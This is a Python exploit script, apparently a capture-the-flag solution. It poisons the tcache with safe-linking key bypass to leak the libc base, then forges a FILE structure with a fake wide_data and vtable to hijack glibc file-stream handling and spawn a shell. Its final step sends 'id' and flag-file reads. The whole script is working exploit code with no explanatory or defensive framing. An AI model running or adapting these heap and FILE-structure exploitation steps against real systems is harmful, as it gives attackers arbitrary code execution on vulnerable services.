import sys
sys.path.insert(0,'.')
from raw import C
from exploit_lib import dump,u64,p64
SZ=1024; SZ2=32
c=C(); c.add(0,SZ,b'A'*SZ); c.add(1,SZ,b'B'*SZ); c.delete(0); c.delete(1)
m0=u64(dump(c.show(0))); key=u64(dump(c.show(0)),8); m1=u64(dump(c.show(1)))
hi=m0; ch0=m1^m0; ch1=ch0+0x410
c.edit(1,p64(hi^0x404070)+p64(key)); c.add(2,SZ,b'Z'*SZ); c.add(3,SZ,b'\x00'*8)
base=u64(dump(c.show(3)),16)-0x2355c0
print('[+] base',hex(base),'heap FILE',hex(ch1))
WD=ch1+0x200; WV=ch1+0x300
f=bytearray(0x400)
f[0:8]=b'  sh\x00\x00\x00\x00'
f[0x20:0x28]=p64(ch1+0x380)      # FILE write_base nonzero -> skip _IO_doallocbuf
f[0x28:0x30]=p64(ch1+0x381)      # write_ptr
f[0x88:0x90]=p64(base+0x236790)  # real lock
f[0xa0:0xa8]=p64(WD)             # wide_data
f[0xc0:0xc8]=p64(0)              # mode
f[0xd8:0xe0]=p64(base+0x233228-0x20)  # shifted vtable
# wide_data at +0x200
f[0x200+0x18:0x200+0x20]=p64(0)  # write_base = 0
f[0x200+0x30:0x200+0x38]=p64(0)  # buf_base = 0
f[0x200+0xe0:0x200+0xe8]=p64(WV)
# wide_vtable at +0x300, __doallocate slot +0x68
f[0x300+0x68:0x300+0x70]=p64(base+0x5c4c0)
c.edit(2,bytes(f))
print('[+] fake FILE written')
c.add(4,SZ2,b'C'*SZ2); c.add(5,SZ2,b'D'*SZ2); c.delete(4); c.delete(5)
n0=u64(dump(c.show(4))); k2=u64(dump(c.show(4)),8)
c.edit(5,p64(n0^0x404080)+p64(k2)); c.add(6,SZ2,b'E'*SZ2)
r=c.add(7,SZ2,p64(ch1)+p64(0))
print('[+] add7',repr(r[:50]) if r else 'CRASH')
c.s.settimeout(1.0)
try: o=c.s.recv(8192)
except: o=b''
c.send(b'echo PWNED_MARKER; id; cat flag.txt /flag /flag.txt 2>/dev/null\n')
try: o2=c.s.recv(8192)
except: o2=b''
print('[+] out',repr(o[:200]),'shell',repr(o2[:400]))
